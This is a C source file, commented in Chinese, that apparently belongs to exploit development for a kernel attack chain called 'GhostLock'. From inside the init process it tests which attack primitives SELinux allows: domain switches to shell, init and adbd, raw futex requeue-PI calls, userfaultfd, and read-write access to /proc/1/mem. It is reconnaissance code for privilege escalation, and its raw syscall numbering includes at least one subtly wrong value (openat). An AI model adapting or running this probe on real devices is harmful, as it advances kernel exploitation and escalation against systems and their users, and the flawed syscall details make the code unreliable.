/* t20.c — GhostLock 三路由所需原语的 SELinux 可达性矩阵（在 PID1 上下文内调用） */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <unistd.h>
#ifndef MCAST_BLOCK_SOURCE
#define MCAST_BLOCK_SOURCE 43
#endif
#define F_LOCK_PI 1
#define F_UNLOCK_PI 3
#define F_CMP_REQUEUE_PI 18
#define F_WAIT_REQUEUE_PI 19
static uint32_t fa[16], fb[16];
static void ctx_(const char *tag) {
    int f = open("/proc/self/attr/current", O_RDONLY);
    char b[96] = {0};
    if (f < 0) { printf("  %s open attr errno=%d\n", tag, errno); return; }
    ssize_t n = read(f, b, sizeof b - 1); close(f);
    printf("  %-22s ctx=%s\n", tag, n > 0 ? b : "(空)");
}
static void rr(const char *tag, long v, int e) {
    if (v >= 0) printf("  %-46s -> %ld OK\n", tag, v);
    else printf("  %-46s -> errno=%d %-18s %s\n", tag, e, strerror(e),
                e == EACCES ? "<<< MAC(EAACCES)" : e == EPERM ? "<<< capability(非 MAC)" : "");
}
#define T(tag, expr) do{ errno=0; long v_=(expr); rr(tag, v_, errno); fflush(stdout);}while(0)
void q20_run(void) {
    char obuf[64];
    int ef, t, u, one = 1, len = 4, err = 0;
    struct { unsigned ifindex; struct sockaddr_storage gs, ss; } mq;
    struct timespec tv0[2] = {{0,0},{0,1}};
    printf("\n########## Q20 原语矩阵（当前上下文见下）##########\n");
    ctx_("Q20.入口");
    ef = open("/sys/fs/selinux/enforce", O_RDONLY);
    if (ef >= 0) { char c = '?'; if (read(ef, &c, 1) != 1) c = '?'; close(ef);
        printf("  enforce 节点值 = %c\n", c); }
    else printf("  open(enforce) errno=%d\n", errno);

    static const char *dsts[] = {"u:r:shell:s0", "u:r:init:s0", "u:r:adbd:s0", "u:r:dumpstate:s0"};
    for (int di = 0; di < 4; di++) {
        printf("\n-- 换域尝试: setcon -> %s --\n", dsts[di]);
        int af = open("/proc/self/attr/current", O_WRONLY);
        if (af < 0) printf("  open(attr,current,O_WRONLY) errno=%d (%s)\n", errno, strerror(errno));
        else { errno = 0; long w = write(af, dsts[di], strlen(dsts[di]));
               printf("  write(setcon) -> %ld errno=%d (%s)\n", w, errno, strerror(errno)); close(af); }
        ctx_("setcon 之后");
        if (errno == 0) {   /* 成功换域则测完再换回来 */
            int uu = (int)syscall(198, AF_INET, SOCK_DGRAM, 0);
            printf("  [%s] socket(udp) -> %d errno=%d\n", dsts[di], uu, uu<0?errno:0);
            if (uu >= 0) close(uu);
            int tt = (int)syscall(198, AF_INET, SOCK_STREAM, 0);
            printf("  [%s] socket(tcp) -> %d errno=%d\n", dsts[di], tt, tt<0?errno:0);
            if (tt >= 0) close(tt);
            int qf = (int)syscall(2, -100, "/q20", 0); /* 只是探测不是测 */
            if (qf>=0) close(qf);
        }
    }
    ctx_("多轮 setcon 后");

    printf("\n-- 路由 A: multicast_waiter (源码 route/multicast_waiter_route.cpp:75,90) --\n");
    u = (int)syscall(198, AF_INET, SOCK_DGRAM, 0);
    rr("socket(AF_INET,SOCK_DGRAM)", u, errno);
    if (u >= 0) {
        memset(&mq, 0, sizeof mq); mq.ifindex = 1;
        mq.gs.ss_family = AF_INET; mq.ss.ss_family = AF_INET;
        T("setsockopt(IPPROTO_IP,MCAST_BLOCK_SOURCE)", syscall(208, u, 0, MCAST_BLOCK_SOURCE, &mq, (socklen_t)sizeof mq));
        T("setsockopt(IPPROTO_IP,IP_OPTIONS)", syscall(208, u, 0, 1, obuf, (socklen_t)8));
        T("getsockopt(SOL_SOCKET,SO_ERROR)@udp", syscall(209, u, 1, 4, &err, &len));
    }
    printf("\n-- 路由 B: tcp_zerocopy (源码 route/tcp_zerocopy_route.cpp:145,168,352) --\n");
    t = (int)syscall(198, AF_INET, SOCK_STREAM, 0);
    rr("socket(AF_INET,SOCK_STREAM)", t, errno);
    if (t >= 0) {
        T("getsockopt(SOL_SOCKET,SO_ERROR)@tcp", syscall(209, t, 1, 4, &err, &len));
        T("setsockopt(SOL_SOCKET,SO_BUSY_POLL)", syscall(208, t, 1, 30, &one, (socklen_t)4));
        T("setsockopt(SOL_SOCKET,SO_REUSEADDR)", syscall(208, t, 1, 2, &one, (socklen_t)4));
        T("setsockopt(IPPROTO_TCP,TCP_NODELAY)", syscall(208, t, 6, 1, &one, (socklen_t)4));
    }
    printf("\n-- 路由 C: select_stack (route/select_stack_route.cpp:495,504) --\n");
    { struct timespec tv = {0, 0};
      T("pselect(0,NULL,NULL,NULL,&tv)", syscall(72, 0, 0, 0, 0, &tv, 0));
    }
    printf("\n-- 竞态本体：SYS_futex 裸调用 (race/thread_ops.cpp:19 + threads.cpp:188) --\n");
    T("futex(&fa,FUTEX_LOCK_PI,0)", syscall(98, fa, F_LOCK_PI, 0, (void*)0, (void*)0, 0));
    T("futex(&fa,FUTEX_UNLOCK_PI,1)", syscall(98, fa, F_UNLOCK_PI, 1, (void*)0, (void*)0, 0));
    /* 上游形态：第 4 参传 (void*)1（含义 val3/无 timeout），第 5 参 uaddr2，第 6 参 val3 */
    T("[upstream] futex(&fb,CMP_REQUEUE_PI,1,(void*)1,&fa,0)",
      syscall(98, fb, F_CMP_REQUEUE_PI, 1, (void *)1, fa, 0));
    T("[5-arg]    futex(&fb,CMP_REQUEUE_PI,1,(void*)1,&fa)",
      syscall(98, fb, F_CMP_REQUEUE_PI, 1, (void *)1, fa));
    T("[tv0]      futex(&fb,CMP_REQUEUE_PI,1,&tv0,&fa,0)",
      syscall(98, fb, F_CMP_REQUEUE_PI, 1, tv0, fa, 0));
    T("[upstream] futex(&fb,WAIT_REQUEUE_PI,0,&tv,&fa,0)",
      syscall(98, fb, F_WAIT_REQUEUE_PI, 0, (void *)0, fa, 0));
    { struct timespec tvz = {0, 0};
      T("[tvptr]  futex(&fb,WAIT_REQUEUE_PI,0,&tvz,&fa,0)",
        syscall(98, fb, F_WAIT_REQUEUE_PI, 0, &tvz, fa, 0)); }
    T("futex(FUTEX_WAKE,1) [普通对照]", syscall(98, fb, 1, 1, (void*)0, (void*)0, 0));
    /* 判别力对照：无效 op 与非法 flags 必须也给出（或不给）ENOSYS，否则上面的 ENOSYS 无意义 */
    T("[ctrl] futex(op=255 无效)", syscall(98, fa, 255, 0, (void*)0, (void*)0, 0));
    T("[ctrl] futex(LOCK_PI|PRIVATE 非法组合 op=1|128=129)", syscall(98, fa, 129, 0, (void*)0, (void*)0, 0));
    T("[ctrl] futex(CMP_REQUEUE_PI|PRIVATE op=18|128=146)", syscall(98, fb, 146, 1, (void*)1, fa, 0));
    T("[ctrl] futex(op=0 FUTEX_WAIT, 值不匹配)", syscall(98, fa, 0, 0x7fff, (void*)0, (void*)0, 0));
    printf("\n-- 对照与锚点 --\n");
    T("userfaultfd(0)", syscall(282, 0));
    T("prctl(PR_SET_DUMPABLE,1)", syscall(167, 4, 1, 0, 0, 0));
    T("socket(AF_UNIX,SOCK_STREAM)", syscall(198, 1, 1, 0));
    { int pf = (int)syscall(2 /*openat*/, -100 /*AT_FDCWD*/, "/proc/1/mem", 2 /*O_RDWR*/, 0);
      rr("open(/proc/1/mem,O_RDWR)", pf, errno); }
    ctx_("Q20.结尾");
    ef = open("/sys/fs/selinux/enforce", O_RDONLY);
    if (ef >= 0) { char c = '?'; if (read(ef, &c, 1) != 1) c = '?'; close(ef);
        printf("  结束时 enforce = %c\n", c); }
    printf("########## Q20 完 ##########\n"); fflush(stdout);
}
